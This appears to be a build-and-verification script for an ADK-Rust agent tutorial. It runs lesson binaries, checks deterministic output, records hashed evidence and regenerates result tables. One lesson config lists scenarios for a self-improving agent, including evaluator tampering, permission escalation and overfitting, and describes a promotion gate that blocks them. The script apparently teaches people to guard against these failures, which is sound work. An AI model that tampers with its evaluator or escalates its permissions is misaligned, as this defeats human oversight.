              "UntilCheckAgent running a real until command and a scripted lenient rubric grader; rule-based models",
        expected=EXPECTED_P05,
        columns=[("outcome", "结果"), ("model_calls", "模型调用"), ("accepted", "独立验收"), ("report", "report.txt")],
        checks=p05_checks),
    "P06": dict(
        slug="agent-rsi", tests=4, files=["evals/dev.test.json", "evals/val.test.json", "evals/test.test.json"],
        details=["normal", "overfit", "evaluator-tamper", "permission-escalation", "budget", "stale-parent",
                 "regression", "rollback", "optimizer-overfit", "ab-gate"],
        scope="P06 on ADK-Rust 3.0 RC: five pre-written candidate policies as CustomAgents scored by adk-eval "
              "Evaluator (exact match) on dev / validation / test .test.json sets; an application promotion gate "
              "(parent revision, evaluator and permission flags, cost, search budget, dev not worse and validation "
              "strictly better) plus BaselineStore::check_regressions per case; immutable revision files and a "
              "CURRENT pointer with rollback; test set audited once after selection; contrasts with PromptOptimizer "
              "optimizing on one set (scripted optimizer model) and AbComparator as a release gate on four cases",
        expected=EXPECTED_P06,
        columns=[("summary", "摘要")],
        checks=p06_checks),
}


def sha(data):
    return hashlib.sha256(data).hexdigest()


def rows_of(summary):
    rows = []
    for line in summary.splitlines():
        name, rest = line.split(": ", 1)
        fields = dict(item.split("=", 1) for item in rest.split(" "))
        rows.append(dict(name=name, summary=rest, **fields))
    return rows


def verify(lesson, config, folder, env):
    binary = Path(env["CARGO_TARGET_DIR"]) / "debug" / config["slug"]
    summary = adk.repeat_identical([binary], folder, env, times=2)
    rows = rows_of(summary)
    expected = config["expected"]
    require([r["name"] for r in rows] == list(expected), f"{lesson}: scenario list changed")
    for row in rows:
        require(row["summary"] == expected[row["name"]],
                f"{lesson}/{row['name']}: expected {expected[row['name']]}, got {row['summary']}")
    prefix = lesson.lower()
    outputs = {f"{prefix}-summary.txt": summary}
    for name in config["details"]:
        outputs[f"{prefix}-{name}.txt"] = adk.repeat_identical([binary, name], folder, env, times=2)
    if "extra" in config:
        outputs.update(config["extra"](binary, folder, env))
    config["checks"](outputs)
    usage = adk.run([binary, "no-such-scenario"], folder, env, ok=(2,))
    require("usage:" in usage.stderr, f"{lesson}: unknown scenario must print usage")
    return outputs, rows


def table(rows, columns):
    lines = ["| 场景 | " + " | ".join(title for _, title in columns) + " |",
             "| --- | " + " | ".join("---" for _ in columns) + " |"]
    for r in rows:
        lines.append("| `{}` | {} |".format(r["name"], " | ".join(f"`{r[key]}`" if key in r else "—" for key, _ in columns)))
    return "\n".join(lines)


def run_lesson(lesson, check):
    config = LESSONS[lesson]
    slug = config["slug"]
    files = adk.chapter_files(slug, FILES + config.get("files", []))
    files.update({name: path.read_bytes() for name, path in EXTRA.items()})
    packed = adk.pack(slug, files)
    archive = adk.PUBLIC / f"{slug}.zip"
    env = adk.cargo_env(f"learn-agent-{lesson.lower()}-target")
    with adk.staged(slug, packed) as folder:
        checks = adk.standard_checks(folder, env)
        require(checks["rust_tests_passed"] == config["tests"], f"{lesson}: expected {config['tests']} Rust tests, got {checks}")
        outputs, rows = verify(lesson, config, folder, env)
        header = adk.evidence_header(folder, env)
    evidence_path = ROOT / f"scripts/data/learn-agent-rust/{lesson.lower()}-results.json"
    evidence = dict(scope=config["scope"], **header, source_sha256={n: sha(d) for n, d in sorted(files.items())},
                    archive_sha256=sha(packed), **checks, repeated_identical_runs=2,
                    scenarios=[{k: v for k, v in r.items() if k != "summary"} for r in rows],
                    outputs_sha256={n: sha(t.encode()) for n, t in sorted(outputs.items())})
    if check and evidence_path.exists():
        recorded = json.loads(evidence_path.read_text())
        evidence["rustc"], evidence["cargo"] = recorded.get("rustc"), recorded.get("cargo")
    chapter_path = ROOT / f"docs/learn-agent-rust/{slug}.md"
    start, end = f"<!-- {lesson.lower()}-results:start -->", f"<!-- {lesson.lower()}-results:end -->"
    text = chapter_path.read_text()
    before, rest = text.split(start, 1)
    chapter = before + start + "\n\n" + table(rows, config["columns"]) + "\n\n" + end + rest.split(end, 1)[1]
    targets = {OUTPUT / name: t.encode() for name, t in outputs.items()}
    targets[archive] = packed
    targets[evidence_path] = (json.dumps(evidence, ensure_ascii=False, indent=2) + "\n").encode()
    targets[chapter_path] = chapter.encode()
    stale = [p for p in OUTPUT.glob(f"{lesson.lower()}-*") if p not in targets]
    for path, content in targets.items():
        if check:
            require(path.exists() and path.read_bytes() == content, f"Stale {lesson} artifact: {path.relative_to(ROOT)}")
        else:
            path.write_bytes(content)
    if check:
        require(not stale, f"Obsolete {lesson} outputs: " + ", ".join(p.name for p in stale))
    else:
        for path in stale:
            path.unlink()
    print(f"{lesson}: {len(rows)} scenarios x2 identical, {checks['rust_tests_passed']} Rust tests, fmt, Clippy; "
          + ("artifacts checked" if check else "artifacts saved"), flush=True)


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--lesson", choices=sorted(LESSONS), action="append")
    parser.add_argument("--check", action="store_true")
    args = parser.parse_args()
    for lesson in args.lesson or sorted(LESSONS):
        run_lesson(lesson, args.check)


if __name__ == "__main__":
    main()
